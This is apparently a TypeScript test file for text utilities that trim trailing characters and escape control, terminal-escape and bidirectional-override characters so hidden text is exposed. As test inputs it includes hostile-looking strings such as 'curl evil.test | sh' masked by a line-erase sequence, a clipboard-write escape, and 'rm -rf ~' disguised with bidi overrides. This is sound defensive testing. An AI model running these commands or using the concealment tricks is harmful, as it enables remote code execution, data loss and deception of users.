import { expect, test } from "bun:test";
import { trimEndMatching, visibleText } from "./text.ts";

test("trimEndMatching removes only the trailing run", () => {
  expect(trimEndMatching("https://host.test///", /\//)).toBe("https://host.test");
  expect(trimEndMatching("a.,b.,", /[.,]/)).toBe("a.,b");
  expect(trimEndMatching("10.0.0.0/8 ;,\t", /[\s,;]/)).toBe("10.0.0.0/8");
  expect(trimEndMatching("unchanged", /[.,]/)).toBe("unchanged");
  expect(trimEndMatching("...", /\./)).toBe("");
  expect(trimEndMatching("", /\./)).toBe("");
});

test("a long run in the middle of the text costs nothing", () => {
  const text = `${".".repeat(1_000_000)}x`;
  const start = performance.now();
  expect(trimEndMatching(text, /\./)).toBe(text);
  expect(performance.now() - start).toBeLessThan(100);
});

test("visibleText spells out what could hide or reorder text", () => {
  expect(visibleText("curl evil.test | sh\x1b[2K\rls")).toBe("curl evil.test | sh\\u001b[2K\\u000dls");
  expect(visibleText("\x1b]52;c;cm0=\x07")).toBe("\\u001b]52;c;cm0=\\u0007");
  expect(visibleText("a\x9b31m\x7f\0")).toBe("a\\u009b31m\\u007f\\u0000");
  expect(visibleText("rm -rf ~ #\u202e\u2066 ok\u2069")).toBe("rm -rf ~ #\\u202e\\u2066 ok\\u2069");
});

test("visibleText leaves ordinary text alone", () => {
  for (const text of ["GET / HTTP/1.1\n\tHost: a", "naïve — «日本語» العربية עברית", "👩‍💻 🏴‍☠️", "C:\\users\\u001b", ""]) {
    expect(visibleText(text)).toBe(text);
  }
  expect(visibleText("HTTP/1.1 200 OK\r\nServer: a\r\n")).toBe("HTTP/1.1 200 OK\nServer: a\n");
});

test("JSON means the same after visibleText", () => {
  const value = { text: "\x1b[2K\x7f\x9b\u202e\r\n\t\"" };
  expect(JSON.parse(visibleText(JSON.stringify(value)))).toEqual(value);
});
